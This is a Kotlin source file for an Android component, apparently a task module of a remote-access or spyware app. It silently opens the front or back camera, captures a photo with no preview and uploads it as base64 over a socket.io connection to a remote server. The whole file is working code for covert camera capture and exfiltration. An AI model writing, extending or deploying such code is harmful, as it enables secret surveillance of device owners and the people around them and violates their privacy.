package mr.suraj.tasks

import android.content.Context
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.media.ImageReader
import android.os.Handler
import android.os.HandlerThread
import android.util.Base64
import android.util.Log
import android.util.Size
import io.socket.client.Socket
import mr.suraj.utils.Constants
import org.json.JSONObject
import java.text.SimpleDateFormat
import java.util.*
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import kotlinx.coroutines.withTimeoutOrNull
import kotlin.coroutines.resume
import kotlin.coroutines.suspendCoroutine

class CameraTask(
    private val ctx: Context,
    private val socket: Socket,
    private val cameraType: String = "back" // "back" or "front"
) : BaseTask(ctx) {

    private var cameraDevice: CameraDevice? = null
    private var imageReader: ImageReader? = null
    private var backgroundHandler: Handler? = null
    private var backgroundThread: HandlerThread? = null

    suspend fun execute() = withContext(Dispatchers.IO) {
        try {
            Log.d(Constants.tag, "CameraTask started - camera type: $cameraType")
            startBackgroundThread()
            Log.d(Constants.tag, "Background thread started")
            
            // Use timeout to prevent hanging
            val photoData = withTimeoutOrNull(10000L) {
                capturePhoto()
            } ?: ByteArray(0)
            
            Log.d(Constants.tag, "Photo captured, size: ${photoData.size} bytes")
            
            if (photoData.isEmpty()) {
                Log.e(Constants.tag, "No photo data received - retrying once...")
                // Small delay before retry
                kotlinx.coroutines.delay(500)
                val retryData = withTimeoutOrNull(10000L) {
                    capturePhoto()
                } ?: ByteArray(0)
                Log.d(Constants.tag, "Retry photo captured, size: ${retryData.size} bytes")
                sendPhotoToServer(retryData)
            } else {
                sendPhotoToServer(photoData)
            }
        } catch (e: Exception) {
            Log.e(Constants.tag, "Camera error: ${e.message}")
            e.printStackTrace()
            sendError(e.message ?: "Camera capture failed")
        } finally {
            cleanup()
            Log.d(Constants.tag, "CameraTask cleanup completed")
        }
    }

    private fun startBackgroundThread() {
        backgroundThread = HandlerThread("CameraBackground").apply {
            start()
            backgroundHandler = Handler(looper)
        }
    }

    private fun stopBackgroundThread() {
        try {
            backgroundThread?.quitSafely()
            backgroundThread?.join()
            backgroundThread = null
            backgroundHandler = null
        } catch (e: InterruptedException) {
            Log.e(Constants.tag, "Error stopping background thread: ${e.message}")
        }
    }

    private suspend fun capturePhoto(): ByteArray = suspendCoroutine { continuation ->
        var isResumed = false
        var hasReceivedImage = false
        
        fun resumeOnce(data: ByteArray) {
            synchronized(this) {
                if (!isResumed) {
                    isResumed = true
                    continuation.resume(data)
                }
            }
        }
        
        try {
            Log.d(Constants.tag, "capturePhoto: Starting camera setup...")
            val manager = ctx.getSystemService(Context.CAMERA_SERVICE) as CameraManager
            
            // Check if camera permission is granted
            if (ctx.checkSelfPermission(android.Manifest.permission.CAMERA) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                Log.e(Constants.tag, "Camera permission not granted!")
                resumeOnce(ByteArray(0))
                return@suspendCoroutine
            }
            
            // Select camera (0 = back, 1 = front)
            val cameraId = if (cameraType == "front") {
                manager.cameraIdList.find { id ->
                    val characteristics = manager.getCameraCharacteristics(id)
                    characteristics.get(CameraCharacteristics.LENS_FACING) == CameraCharacteristics.LENS_FACING_FRONT
                } ?: manager.cameraIdList[0]
            } else {
                manager.cameraIdList.find { id ->
                    val characteristics = manager.getCameraCharacteristics(id)
                    characteristics.get(CameraCharacteristics.LENS_FACING) == CameraCharacteristics.LENS_FACING_BACK
                } ?: manager.cameraIdList[0]
            }
            
            Log.d(Constants.tag, "capturePhoto: Selected camera ID: $cameraId (type: $cameraType)")

            val characteristics = manager.getCameraCharacteristics(cameraId)
            val jpegSizes = characteristics.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)
                ?.getOutputSizes(ImageFormat.JPEG)
            
            // Use a medium size for better compatibility
            val size = jpegSizes?.find { it.width <= 1920 && it.height <= 1080 } 
                ?: jpegSizes?.firstOrNull() 
                ?: Size(1920, 1080)
            Log.d(Constants.tag, "capturePhoto: Image size: ${size.width}x${size.height}")

            imageReader = ImageReader.newInstance(size.width, size.height, ImageFormat.JPEG, 2)
            
            imageReader?.setOnImageAvailableListener({ reader ->
                try {
                    Log.d(Constants.tag, "capturePhoto: Image available!")
                    val image = reader.acquireNextImage()  // Use acquireNextImage instead of acquireLatestImage
                    if (image != null) {
                        try {
                            val buffer = image.planes[0].buffer
                            val bytes = ByteArray(buffer.remaining())
                            buffer.get(bytes)
                            image.close()  // Close image immediately after reading buffer
                            hasReceivedImage = true
                            Log.d(Constants.tag, "capturePhoto: Captured ${bytes.size} bytes")
                            if (bytes.isNotEmpty()) {
                                resumeOnce(bytes)
                            }
                        } catch (e: Exception) {
                            Log.e(Constants.tag, "Buffer read error: ${e.message}")
                            try { image.close() } catch (_: Exception) {}
                        }
                    } else {
                        Log.e(Constants.tag, "capturePhoto: Image was null")
                    }
                } catch (e: Exception) {
                    Log.e(Constants.tag, "Image capture error: ${e.message}")
                    e.printStackTrace()
                }
            }, backgroundHandler)

            Log.d(Constants.tag, "capturePhoto: Opening camera...")
            manager.openCamera(cameraId, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    Log.d(Constants.tag, "capturePhoto: Camera opened successfully")
                    cameraDevice = camera
                    takePicture(camera, ::resumeOnce)
                }

                override fun onDisconnected(camera: CameraDevice) {
                    Log.w(Constants.tag, "capturePhoto: Camera disconnected")
                    camera.close()
                    cameraDevice = null
                    if (!hasReceivedImage) {
                        resumeOnce(ByteArray(0))
                    }
                }

                override fun onError(camera: CameraDevice, error: Int) {
                    Log.w(Constants.tag, "capturePhoto: Camera error code: $error (continuing to wait for image)")
                    // Don't close camera or resume on error code 4 - image may still be available
                    // Error 4 = ERROR_CAMERA_DEVICE but image capture often still succeeds
                    if (error != 4) {
                        camera.close()
                        cameraDevice = null
                        if (!hasReceivedImage) {
                            resumeOnce(ByteArray(0))
                        }
                    }
                }
            }, backgroundHandler)
            
        } catch (e: Exception) {
            Log.e(Constants.tag, "Camera setup error: ${e.message}")
            e.printStackTrace()
            resumeOnce(ByteArray(0))
        }
    }

    private fun takePicture(camera: CameraDevice, resumeCallback: (ByteArray) -> Unit) {
        try {
            Log.d(Constants.tag, "takePicture: Creating capture request...")
            val captureBuilder = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
            captureBuilder.addTarget(imageReader!!.surface)
            captureBuilder.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO)
            captureBuilder.set(CaptureRequest.JPEG_QUALITY, 90.toByte())

            Log.d(Constants.tag, "takePicture: Creating capture session...")
            camera.createCaptureSession(
                listOf(imageReader!!.surface),
                object : CameraCaptureSession.StateCallback() {
                    override fun onConfigured(session: CameraCaptureSession) {
                        try {
                            Log.d(Constants.tag, "takePicture: Session configured, capturing...")
                            session.capture(captureBuilder.build(), object : CameraCaptureSession.CaptureCallback() {
                                override fun onCaptureCompleted(
                                    session: CameraCaptureSession,
                                    request: CaptureRequest,
                                    result: TotalCaptureResult
                                ) {
                                    Log.d(Constants.tag, "Photo captured successfully")
                                }
                            }, backgroundHandler)
                        } catch (e: Exception) {
                            Log.e(Constants.tag, "Capture error: ${e.message}")
                        }
                    }

                    override fun onConfigureFailed(session: CameraCaptureSession) {
                        Log.e(Constants.tag, "Camera session configuration failed")
                    }
                },
                backgroundHandler
            )
        } catch (e: Exception) {
            Log.e(Constants.tag, "Take picture error: ${e.message}")
        }
    }

    private fun sendPhotoToServer(photoData: ByteArray) {
        try {
            if (photoData.isEmpty()) {
                sendError("No photo data captured")
                return
            }

            val timestamp = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(Date())
            val fileName = "camera_${cameraType}_$timestamp.jpg"
            val base64Photo = Base64.encodeToString(photoData, Base64.NO_WRAP)
            
            val data = JSONObject().apply {
                put("dataType", "camera")
                put("fileName", fileName)
                put("fileSize", photoData.size)
                put("cameraType", cameraType)
                put("imageData", base64Photo)
                put("timestamp", System.currentTimeMillis())
            }

            socket.emit("cameraData", data)
            Log.d(Constants.tag, "Photo uploaded: $fileName, size: ${photoData.size} bytes")
        } catch (e: Exception) {
            Log.e(Constants.tag, "Error sending photo: ${e.message}")
            sendError(e.message ?: "Upload failed")
        }
    }

    private fun sendError(message: String) {
        val data = JSONObject().apply {
            put("dataType", "camera")
            put("error", message)
            put("timestamp", System.currentTimeMillis())
        }
        socket.emit("cameraData", data)
    }

    private fun cleanup() {
        try {
            cameraDevice?.close()
            cameraDevice = null
            imageReader?.close()
            imageReader = null
            stopBackgroundThread()
        } catch (e: Exception) {
            Log.e(Constants.tag, "Cleanup error: ${e.message}")
        }
    }
}
